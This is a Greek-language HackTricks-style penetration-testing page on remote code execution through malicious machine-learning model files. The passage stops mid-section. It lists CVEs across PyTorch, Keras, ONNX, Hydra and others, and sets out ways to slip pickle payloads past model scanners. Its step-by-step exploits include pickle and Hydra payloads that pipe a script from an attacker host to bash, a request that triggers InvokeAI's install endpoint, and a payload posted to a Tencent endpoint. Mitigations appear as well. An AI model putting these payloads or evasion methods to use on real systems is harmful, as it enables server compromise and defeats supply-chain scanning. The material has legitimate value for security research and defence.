# <span class="translation-source-anchor" id="models-rce"></span>Μοντέλα RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Φόρτωση μοντέλων σε RCE

Τα μοντέλα μηχανικής μάθησης διαμοιράζονται συνήθως σε διάφορες μορφές, όπως ONNX, TensorFlow, PyTorch κ.λπ. Αυτά τα μοντέλα μπορούν να φορτωθούν στους υπολογιστές των προγραμματιστών ή σε συστήματα παραγωγής για χρήση. Συνήθως, τα μοντέλα δεν πρέπει να περιέχουν κακόβουλο κώδικα, αλλά σε ορισμένες περιπτώσεις το μοντέλο μπορεί να χρησιμοποιηθεί για την εκτέλεση αυθαίρετου κώδικα στο σύστημα, είτε ως προβλεπόμενη λειτουργία είτε λόγω ευπάθειας στη βιβλιοθήκη φόρτωσης μοντέλων.

Ο ακόλουθος πίνακας παραθέτει αντιπροσωπευτικές ευπάθειες αυτής της κατηγορίας:

| **Πλαίσιο / Εργαλείο**        | **Ευπάθεια (CVE, εάν υπάρχει)**                                                    | **Διάνυσμα RCE**                                                                                                                           | **Αναφορές**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Μη ασφαλής αποσειριοποίηση στο* `torch.load` **(CVE-2025-32434)**                                                              | Κακόβουλο pickle στο checkpoint μοντέλου οδηγεί σε εκτέλεση κώδικα (παρακάμπτοντας την προστασία `weights_only`)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | Το SSRF μαζί με τη λήψη κακόβουλου μοντέλου προκαλεί εκτέλεση κώδικα· RCE μέσω αποσειριοποίησης Java στο API διαχείρισης                                        | |
| **NVIDIA Merlin Μετασχηματιστές4Rec** | Μη ασφαλής αποσειριοποίηση checkpoint μέσω του `torch.load` **(CVE-2025-23298)**                                           | Μη έμπιστο checkpoint ενεργοποιεί τον pickle reducer κατά την εκτέλεση του `load_model_trainer_states_from_checkpoint` → εκτέλεση κώδικα στον worker μηχανικής μάθησης            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (διαχειριστές checkpoint SQLite/Redis) | SQLi και μη ασφαλές hook επέκτασης MessagePack **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Το ελεγχόμενο από τον χρήστη κλειδί `filter` εισάγει σύνταξη SQL/JSON-path, το `UNION SELECT` κατασκευάζει μια πλαστή γραμμή checkpoint και, στη συνέχεια, η αποσειριοποίηση `msgpack` εισάγει και καλεί κώδικα Python που έχει επιλέξει ο εισβολέας | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (μη ασφαλές YAML) <br> **CVE-2024-3660** (Keras Lambda)                                                      | Η φόρτωση μοντέλου από YAML χρησιμοποιεί το `yaml.unsafe_load` (εκτέλεση κώδικα) <br> Η φόρτωση μοντέλου με επίπεδο **Lambda** εκτελεί αυθαίρετο κώδικα Python          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (ανάλυση TFLite)                                                                                          | Ένα ειδικά διαμορφωμένο μοντέλο `.tflite` προκαλεί υπερχείλιση ακεραίου → αλλοίωση σωρού (πιθανή απομακρυσμένη εκτέλεση κώδικα)                                                      | |
| **Scikit-learn** (Πάιθον)   | **CVE-2020-13092** (joblib/αποσειριοποίηση pickle)                                                                                           | Η φόρτωση μοντέλου μέσω του `joblib.load` εκτελεί pickle με το ωφέλιμο φορτίο `__reduce__` του εισβολέα                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (μη ασφαλές `np.load`) *αμφισβητείται*                                                                              | Η προεπιλεγμένη συμπεριφορά του `numpy.load` επέτρεπε πίνακες αντικειμένων με pickle – κακόβουλο `.npy/.npz` προκαλεί εκτέλεση κώδικα                                            | |
| **ONNX / Χρόνος εκτέλεσης ONNX**     | **CVE-2022-25882** (παραβίαση διαδρομής καταλόγου) <br> **CVE-2024-5187** (παραβίαση διαδρομής tar)                                                    | Η διαδρομή εξωτερικών βαρών ενός μοντέλου ONNX μπορεί να διαφύγει από τον κατάλογο (ανάγνωση αυθαίρετων αρχείων) <br> Ένα κακόβουλο αρχείο tar μοντέλου ONNX μπορεί να αντικαταστήσει αυθαίρετα αρχεία (οδηγώντας σε απομακρυσμένη εκτέλεση κώδικα) | |
| ONNX Runtime (κίνδυνος σχεδιασμού)  | *(Χωρίς CVE)* προσαρμοσμένοι τελεστές ONNX / ροή ελέγχου                                                                                    | Ένα μοντέλο με προσαρμοσμένο τελεστή απαιτεί τη φόρτωση εγγενούς κώδικα του εισβολέα· σύνθετοι γράφοι μοντέλου καταχρώνται τη λογική για να εκτελέσουν μη προβλεπόμενους υπολογισμούς   | |
| **Διακομιστής NVIDIA Triton**    | **CVE-2023-31036** (παραβίαση διαδρομής)                                                                                          | Η χρήση του API φόρτωσης μοντέλων με ενεργοποιημένο το `--model-control` επιτρέπει παραβίαση σχετικών διαδρομών για εγγραφή αρχείων (π.χ. αντικατάσταση του `.bashrc` για απομακρυσμένη εκτέλεση κώδικα)    | |
| **GGML (μορφή GGUF)**      | **CVE-2024-25664 … 25668** (πολλαπλές υπερχειλίσεις σωρού)                                                                         | Ένα κακοσχηματισμένο αρχείο μοντέλου GGUF προκαλεί υπερχειλίσεις ενδιάμεσης μνήμης σωρού στον αναλυτή, επιτρέποντας την εκτέλεση αυθαίρετου κώδικα στο σύστημα του θύματος                     | |
| **Keras (παλαιότερες μορφές)**   | *(Δεν υπάρχει νέο CVE)* Παλαιό μοντέλο Keras H5                                                                                         | Κακόβουλο μοντέλο HDF5 (`.h5`) με κώδικα σε επίπεδο Lambda, ο οποίος εξακολουθεί να εκτελείται κατά τη φόρτωση (η safe_mode του Keras δεν καλύπτει την παλιά μορφή — «επίθεση υποβάθμισης») | |
| **Άλλα** (γενικά)        | *Σχεδιαστικό ελάττωμα* – σειριοποίηση Pickle                                                                                         | Πολλά εργαλεία ML (π.χ. μορφές μοντέλων που βασίζονται στο pickle, η Python `pickle.load`) εκτελούν αυθαίρετο κώδικα ενσωματωμένο στα αρχεία μοντέλων, αν δεν ληφθούν μέτρα μετριασμού | |
| **NeMo / uni2TS / FlexTok (Ύδρα)** | Μη έμπιστα μεταδεδομένα που διαβιβάζονται στο `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Τα μεταδεδομένα/η διαμόρφωση μοντέλου που ελέγχονται από τον εισβολέα ορίζουν το `_target_` σε αυθαίρετη κλήσιμη συνάρτηση (π.χ. `builtins.exec`) → εκτελείται κατά τη φόρτωση, ακόμη και με «ασφαλείς» μορφές (`.safetensors`, `.nemo`, `config.json` του αποθετηρίου) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Επιπλέον, υπάρχουν ορισμένα μοντέλα που βασίζονται στο pickle της Python, όπως αυτά που χρησιμοποιεί το [PyTorch](https://github.com/pytorch/pytorch/security), τα οποία μπορούν να χρησιμοποιηθούν για την εκτέλεση αυθαίρετου κώδικα στο σύστημα, αν δεν φορτωθούν με `weights_only=True`. Επομένως, κάθε μοντέλο που βασίζεται στο pickle ενδέχεται να είναι ιδιαίτερα ευάλωτο σε αυτού του είδους τις επιθέσεις, ακόμη κι αν δεν αναφέρεται στον παραπάνω πίνακα.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Παράκαμψη στατικών ελέγχων σε σημεία ελέγχου που βασίζονται στο pickle

Μια διαδρομή φόρτωσης μοντέλου που καλεί χωρίς περιορισμούς τις `pickle.load()`, `joblib.load()` ή `torch.load(..., weights_only=False)` αποτελεί σημείο εκτέλεσης, όχι απλώς αναλυτή.<sup>[[22]](#references)</sup> Στο PyTorch 2.6, η `torch.load()` έχει ως προεπιλογή το `weights_only=True` όταν δεν παρέχεται προσαρμοσμένη μονάδα pickle· τα παραδείγματα παρακάτω απαιτούν μη περιορισμένο φορτωτή ή εφαρμογή που απενεργοποιεί αυτή την προστασία, ώστε να φορτωθεί ένα μη υποστηριζόμενο αντικείμενο.<sup>[[4]](#references)</sup> Ένα καθαρό αποτέλεσμα στατικού ελέγχου δεν αλλάζει αυτό το όριο.<sup>[[21]](#references)</sup>

Δείτε την ενότητα [Αποσειριοποίηση Python pickle](../pentesting-web/deserialization/#pickle) για τη βασική πρωτογενή λειτουργία `__reduce__` και τη [λίστα επιτρεπόμενων εισαγωγών ML του Fickling](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) για ελέγχους εισαγωγών κατά την εκτέλεση.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Καταχωρίστε μια κλήσιμη συνάρτηση και, στη συνέχεια, επιλύστε την με το `EXT2`

Ένα pickle μπορεί να καλέσει το `copyreg.add_extension` μέσω του `REDUCE`, καταχωρίζοντας ένα ζεύγος ενότητας/ονόματος με έναν αριθμητικό κωδικό επέκτασης που επιλέγει ο εισβολέας. Ένα μεταγενέστερο `EXT2` επιλύει αυτόν τον κωδικό στην κλήσιμη συνάρτηση, την οποία μπορεί να καλέσει ένα άλλο `REDUCE`. Επομένως, η κρίσιμη κλήσιμη συνάρτηση δεν είναι το όρισμα ενός opcode `GLOBAL` ή `STACK_GLOBAL`. Η Binarly το απέδειξε αυτό με το `multiprocessing.util.spawnv_passfds`· τέσσερις από τους πέντε σαρωτές που αξιολογήθηκαν δεν το εντόπισαν, ενώ το SaferPickle το εντόπισε. Η μεταβολή του μητρώου και η επίλυση του `EXT2` πραγματοποιούνται μέσα στην ίδια λειτουργία αποσειριοποίησης.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Πρόκειται για σκιαγράφηση opcode, όχι για πλήρες σημείο ελέγχου: ο εξωτερικός φορτωτής πρέπει να αποδέχεται τη γύρω ροή pickle. Ένας σαρωτής που αναζητά επικίνδυνες κλήσιμες οντότητες μόνο σε τελεστέους `GLOBAL` παραβλέπει την επόμενη αναζήτηση· ένας σαρωτής χωρίς υποστήριξη `EXT2` μπορεί να αποτύχει προτού εκδώσει πόρισμα. Μια αυστηρή λίστα επιτρεπόμενων στοιχείων θα μπορούσε και πάλι να απορρίψει την ίδια την `copyreg.add_extension`.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Απόκρυψη κατασκευασμένων τύπων αντικειμένων κώδικα πίσω από συνηθισμένες συναρτήσεις

Μια άλλη αλυσίδα pickle μπορεί να αποκτήσει το `FunctionType` από το `type(copy.copy)` και το `CodeType` από το `type(copy.copy.__code__)`, έπειτα να κατασκευάσει ένα αντικείμενο κώδικα από παρεχόμενο bytecode, να το περιτυλίξει ως συνάρτηση και να την καλέσει. Η δημοσιευμένη παραλλαγή αποκτά το `__code__` μέσω του `operator.methodcaller('__getattribute__', '__code__')`, οπότε το pickle δεν χρειάζεται να εισαγάγει κανέναν από τους δύο κατασκευαστές με το όνομά του. Η διάταξη πεδίων και το bytecode του `CodeType(...)` εξαρτώνται από την έκδοση της CPython· ένα payload που έχει κατασκευαστεί για διαφορετικό διερμηνευτή μπορεί να αποτύχει πριν από την εκτέλεση. Το SaferPickle εξακολούθησε να επισημαίνει το δείγμα επίδειξης, αλλά υποβάθμισε την αξιολόγησή του σε `suspicious`· οι άλλοι τέσσερις σαρωτές που αξιολογήθηκαν δεν το εντόπισαν.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Ενεργοποίηση δεύτερης φόρτωσης μοντέλου από όρισμα pickle

Ένα εξωτερικό pickle μπορεί να καλέσει το `torch.storage._load_from_bytes` με όρισμά του ένα σειριοποιημένο μοντέλο που παρέχει ο εισβολέας. Αυτή η συνάρτηση καλεί το `torch.load(io.BytesIO(b), weights_only=False)`, οπότε το εμφωλευμένο μοντέλο αποσειριοποιείται χωρίς τον περιορισμό weights-only, παρότι σε έναν σαρωτή opcode ανώτατου επιπέδου φαίνεται ως bytes που περνούν σε μία κλήσιμη οντότητα. Η εξωτερική φόρτωση πρέπει και πάλι να επιτρέπει αυτή την κλήσιμη οντότητα· το `weights_only=True` δεν κάνει αυτομάτως το εξωτερικό pickle να την αποδεχτεί. Οι σαρωτές που δεν εξετάζουν αναδρομικά τα εμφωλευμένα bytes μπορεί να παραβλέψουν την εσωτερική αλυσίδα `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Επίλυση ονόματος ενότητας παλαιού pickle κατά τη φόρτωση

Για πρωτόκολλα pickle παλαιότερα από την έκδοση 3, η προεπιλεγμένη ρύθμιση της Python `fix_imports=True` αντιστοιχίζει μια αναφορά `GLOBAL` στο `commands.run` προς το `subprocess.run` μέσω του `_compat_pickle.IMPORT_MAPPING`. Έτσι, ένας σαρωτής που συγκρίνει το κυριολεκτικό όνομα της ενότητας με μια λίστα αποκλεισμού για το `subprocess` μπορεί να παραβλέψει την κλήσιμη οντότητα κατά τον χρόνο εκτέλεσης. Αυτό προϋποθέτει έναν φορτωτή που διατηρεί την αντιστοίχιση συμβατότητας και αποδέχεται τα ορίσματα της κλήσης που προκύπτουν.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Παράκαμψη σαρωτή που ελέγχει μόνο ZIP με checkpoint που δεν είναι ZIP

Η επιλογή μορφής μπορεί να αποτύχει ανεξάρτητα από την επιθεώρηση των opcode: η Binarly διαπίστωσε ότι το ModelScan 0.8.8 κατεύθυνε αρχεία `.bin`, `.pt`, `.pth` και `.ckpt` σε σαρωτή PyTorch ειδικό για ZIP και παρέλειπε μια ροή pickle που δεν ήταν ZIP, αντί να καταφύγει στον σαρωτή απλού pickle. Κατέγραψε επίσης μια παλαιού τύπου διάταξη μοντέλου TAR, την οποία δέχεται το `torch.load()`, αλλά δεν εξέτασαν τα ModelScan και JFrog. Πρόκειται για κενά που εξαρτώνται από την έκδοση του σαρωτή, όχι για ιδιότητες κάθε σαρωτή μοντέλων.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Εκτέλεση πριν ο στατικός αναλυτής φτάσει σε κακοσχηματισμένη ουρά

Ένας σαρωτής που διατρέχει πλήρως ένα pickle με το `pickletools.genops()` μπορεί να προκαλέσει εξαίρεση σε ένα περικομμένο opcode μετά από ένα έγκυρο `REDUCE`. Ο μη περιορισμένος unpickler έχει ήδη καλέσει την κλήσιμη οντότητα προτού συναντήσει αυτή την ουρά, ακόμη κι αν ολόκληρη η φόρτωση καταλήξει αργότερα σε εξαίρεση. Στο αναφερόμενο δείγμα, ένα περικομμένο `BINUNICODE` τοποθετήθηκε αμέσως μετά το `REDUCE` που εκτελείται, με αποτέλεσμα να αποτύχει το `pickletools.genops()`, ενώ είχε ήδη συμβεί η παρενέργεια εγγραφής στο αρχείο. Αυτό παρακάμπτει έναν σαρωτή μόνο αν αντιμετωπίζει το σφάλμα ανάλυσης ως ένδειξη καθαρού αρχείου ή παραλείπει το αρχείο. Είναι χρήσιμο μόνο όταν η παρενέργεια έχει σημασία χωρίς να επιστραφεί επιτυχώς ένα μοντέλο· ένας στόχος που απαιτεί την ολοκλήρωση της φόρτωσης μπορεί να απορρίψει το τεχνούργημα.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Μεταδεδομένα Hydra → RCE (λειτουργεί ακόμη και με safetensors)

Το `hydra.utils.instantiate()` εισάγει και καλεί οποιοδήποτε dotted `_target_` σε ένα αντικείμενο διαμόρφωσης/μεταδεδομένων. Όταν βιβλιοθήκες όπως το Hugging Face Transformers περνούν **μη έμπιστα μεταδεδομένα μοντέλου** στο `instantiate()`, ένας εισβολέας μπορεί να δώσει ένα callable και ορίσματα που εκτελούνται αμέσως κατά τη φόρτωση του μοντέλου (δεν απαιτείται pickle).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Παράδειγμα payload (λειτουργεί στο `.nemo` `model_config.yaml`, στο `config.json` του repo ή στο `__metadata__` μέσα στο `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Βασικά σημεία:
- Ενεργοποιείται πριν από την αρχικοποίηση του μοντέλου στα NeMo `restore_from/from_pretrained`, στους coders Hugging Face του uni2TS και στους φορτωτές FlexTok.
- Η λίστα αποκλεισμού συμβολοσειρών του Hydra μπορεί να παρακαμφθεί μέσω εναλλακτικών διαδρομών εισαγωγής (π.χ. `enum.bltns.eval`) ή ονομάτων που επιλύονται από την εφαρμογή (π.χ. `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- Το FlexTok αναλύει επίσης μεταδεδομένα σε μορφή συμβολοσειράς με το `ast.literal_eval`, επιτρέποντας DoS (υπερβολική κατανάλωση CPU/μνήμης) πριν από την κλήση Hydra.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE στο InvokeAI μέσω `torch.load` (CVE-2024-12029)

Το `InvokeAI` είναι μια δημοφιλής διεπαφή ιστού ανοιχτού κώδικα για το Stable-Diffusion. Οι εκδόσεις **5.3.1 – 5.4.2** εκθέτουν το REST endpoint `/api/v2/models/install`, το οποίο επιτρέπει στους χρήστες να κατεβάζουν και να φορτώνουν μοντέλα από αυθαίρετες διευθύνσεις URL.<sup>[[1]](#references)</sup>

Εσωτερικά, το endpoint καλεί τελικά:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Όταν το παρεχόμενο αρχείο είναι ένα **checkpoint PyTorch (`*.ckpt`)**, το `torch.load` εκτελεί **αποσειριοποίηση pickle**.  Επειδή το περιεχόμενο προέρχεται απευθείας από διεύθυνση URL που ελέγχεται από τον χρήστη, ένας εισβολέας μπορεί να ενσωματώσει στο checkpoint ένα κακόβουλο αντικείμενο με προσαρμοσμένη μέθοδο `__reduce__`· η μέθοδος εκτελείται **κατά την αποσειριοποίηση**, οδηγώντας σε **απομακρυσμένη εκτέλεση κώδικα (RCE)** στον διακομιστή InvokeAI.

Στην ευπάθεια αποδόθηκε το **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Οδηγός βήμα προς βήμα για την εκμετάλλευση

1. Δημιουργήστε ένα κακόβουλο checkpoint:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Φιλοξενήστε το `payload.ckpt` σε έναν διακομιστή HTTP που ελέγχετε (π.χ. `http://ATTACKER/payload.ckpt`).
3. Ενεργοποιήστε το ευάλωτο endpoint (δεν απαιτείται έλεγχος ταυτότητας):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Όταν το InvokeAI κατεβάζει το αρχείο, καλεί το `torch.load()` → εκτελείται το gadget `os.system` και ο εισβολέας αποκτά τη δυνατότητα εκτέλεσης κώδικα στο περιβάλλον της διεργασίας InvokeAI.

Έτοιμο exploit: η λειτουργική μονάδα **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` αυτοματοποιεί ολόκληρη τη διαδικασία.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Προϋποθέσεις

•  InvokeAI 5.3.1-5.4.2 (η προεπιλεγμένη τιμή της σημαίας scan είναι **false**)
•  Το `/api/v2/models/install` είναι προσβάσιμο από τον εισβολέα
•  Η διεργασία έχει δικαιώματα εκτέλεσης εντολών κελύφους

#### <span class="translation-source-anchor" id="mitigations"></span>Μέτρα μετριασμού

* Αναβαθμίστε σε **InvokeAI ≥ 5.4.3** – η ενημέρωση κώδικα ορίζει την τιμή `scan=True` ως προεπιλογή και πραγματοποιεί σάρωση για κακόβουλο λογισμικό πριν από την αποσειριοποίηση.<sup>[[2]](#references)</sup>
* Για λεξικά καταστάσεων τενσόρων, χρησιμοποιήστε το τεκμηριωμένο API `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Αυτό περιορίζει την αποσειριοποίηση με pickle, αλλά δεν αποτρέπει την άρνηση υπηρεσίας.<sup>[[4]](#references)</sup>
* Εφαρμόστε λίστες επιτρεπόμενων πηγών / υπογραφές για τις πηγές μοντέλων και εκτελέστε την υπηρεσία με τα ελάχιστα απαραίτητα δικαιώματα.

> ⚠️ Να θυμάστε ότι **κάθε** μορφότυπος που βασίζεται στο Python pickle (συμπεριλαμβανομένων πολλών αρχείων `.pt`, `.pkl`, `.ckpt`, `.pth`) είναι εγγενώς μη ασφαλής για αποσειριοποίηση από μη έμπιστες πηγές.

---

Για παλαιότερες εκδόσεις του InvokeAI πίσω από αντίστροφο διακομιστή μεσολάβησης, προσθέστε αυτούς τους κανόνες στην υπάρχουσα θέση του διακομιστή μεσολάβησης για την εγκατάσταση μοντέλων. Το Nginx σταματά στον πρώτο κανόνα που ταιριάζει, επομένως η λίστα επιτρεπόμενων της CI πρέπει να προηγείται του `deny all`· αν αντιστρέψετε τη σειρά τους, θα αποκλειστούν και οι πελάτες CI.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 RCE στο NVIDIA Merlin Transformers4Rec μέσω μη ασφαλούς `torch.load` (CVE-2025-23298)

Το Transformers4Rec της NVIDIA (μέρος του Merlin) διέθετε έναν μη ασφαλή φορτωτή checkpoint που καλούσε απευθείας το `torch.load()` σε διαδρομές που παρείχαν οι χρήστες. Επειδή το `torch.load` βασίζεται στο Python `pickle`, ένα checkpoint που ελέγχεται από εισβολέα μπορεί να εκτελέσει αυθαίρετο κώδικα μέσω ενός reducer κατά την αποσειριοποίηση.<sup>[[5]](#references)</sup>

Ευάλωτη διαδρομή (πριν από τη διόρθωση): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Γιατί αυτό οδηγεί σε RCE: Στο Python pickle, ένα αντικείμενο μπορεί να ορίζει έναν reducer (`__reduce__`/`__setstate__`) που επιστρέφει μια κλήσιμη συνάρτηση και ορίσματα. Η κλήσιμη συνάρτηση εκτελείται κατά την αποσειριοποίηση. Αν ένα τέτοιο αντικείμενο υπάρχει σε checkpoint, εκτελείται πριν χρησιμοποιηθούν οποιαδήποτε βάρη.

Ελάχιστο παράδειγμα κακόβουλου checkpoint:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Τρόποι παράδοσης και έκταση επιπτώσεων:
- Μολυσμένα checkpoints/μοντέλα που κοινοποιούνται μέσω αποθετηρίων, κάδων αποθήκευσης ή μητρώων τεχνουργημάτων
- Αυτοματοποιημένες διοχετεύσεις συνέχισης εκτέλεσης/ανάπτυξης που φορτώνουν αυτόματα checkpoints
- Η εκτέλεση γίνεται μέσα σε workers εκπαίδευσης/συμπερασμού, συχνά με αυξημένα δικαιώματα (π.χ. ως root σε containers)

Διόρθωση: Η υποβολή [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) αντικατέστησε την άμεση κλήση `torch.load()` με έναν περιορισμένο αποσειριοποιητή που επιτρέπει μόνο εγκεκριμένους τύπους, υλοποιημένο στο `transformers4rec/utils/serialization.py`. Ο νέος φορτωτής επικυρώνει τους τύπους/τα πεδία και αποτρέπει την κλήση αυθαίρετων συναρτήσεων κατά τη φόρτωση.<sup>[[7]](#references)</sup>

Οδηγίες άμυνας ειδικά για checkpoints PyTorch:
- Μην αποσειριοποιείτε μη έμπιστα δεδομένα με pickle. Προτιμήστε μη εκτελέσιμες μορφές όπως το [Safetensors](https://huggingface.co/docs/safetensors/index) ή το ONNX, όπου είναι δυνατό.
- Αν πρέπει να χρησιμοποιήσετε σειριοποίηση PyTorch, βεβαιωθείτε ότι έχει οριστεί το `weights_only=True` (υποστηρίζεται σε νεότερες εκδόσεις του PyTorch) ή χρησιμοποιήστε έναν προσαρμοσμένο αποσειριοποιητή που επιτρέπει μόνο εγκεκριμένους τύπους, παρόμοιο με την ενημέρωση κώδικα του Transformers4Rec.<sup>[[4]](#references)</sup>
- Εφαρμόστε έλεγχο προέλευσης/υπογραφών μοντέλων και απομονώστε την αποσειριοποίηση σε sandbox (seccomp/AppArmor· χρήστης χωρίς δικαιώματα root· περιορισμένη πρόσβαση στο σύστημα αρχείων και χωρίς εξερχόμενη δικτυακή κίνηση).
- Παρακολουθείτε για απρόσμενες θυγατρικές διεργασίες από υπηρεσίες ML κατά τη φόρτωση checkpoint· ανιχνεύστε τη χρήση των `torch.load()`/`pickle`.

Αναφορές POC και ευπάθειας/διόρθωσης:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Ευάλωτος loader πριν από την ενημέρωση κώδικα: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC κακόβουλου checkpoint: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Loader μετά την ενημέρωση κώδικα: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Παράδειγμα – δημιουργία κακόβουλου μοντέλου PyTorch

- Δημιουργήστε το μοντέλο:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Φορτώστε το μοντέλο:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Αποσειριοποίηση στο Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Το FaceDetection-DSFD της Tencent εκθέτει ένα endpoint `resnet` που αποσειριοποιεί δεδομένα ελεγχόμενα από τον χρήστη. Η ZDI επιβεβαίωσε ότι ένας απομακρυσμένος εισβολέας μπορεί να εξαναγκάσει ένα θύμα να φορτώσει μια κακόβουλη σελίδα/αρχείο, να το κάνει να στείλει ένα ειδικά διαμορφωμένο σειριοποιημένο blob σε αυτό το endpoint και να προκαλέσει αποσειριοποίηση ως `root`, οδηγώντας σε πλήρη παραβίαση.

Η ροή εκμετάλλευσης ακολουθεί το συνηθισμένο μοτίβο κατάχρησης του pickle:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Οποιοδήποτε gadget είναι προσβάσιμο κατά την αποσειριοποίηση (κατασκευαστές, `__setstate__`, callbacks πλαισίου, κ.λπ.) μπορεί να οπλοποιηθεί με τον ίδιο τρόπο, ανεξάρτητα από το αν η μεταφορά έγινε μέσω HTTP, WebSocket ή αρχείου που τοποθετήθηκε σε έναν κατάλογο υπό παρακολούθηση.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>SQLi στο checkpointer του LangGraph → RCE μέσω MessagePack

Αυτή η αλυσίδα επίθεσης είναι ενδιαφέρουσα επειδή ο εισβολέας **δεν χρειάζεται να ανεβάσει κακόβουλο αρχείο μοντέλου**. Αντί γι’ αυτό, η εφαρμογή εκθέτει ένα **API διατήρησης κατάστασης AI agent** (`get_state_history(..., filter=...)`) και τα δεδομένα εισόδου του χρήστη φτάνουν στο εργαλείο δημιουργίας ερωτημάτων του checkpointer.

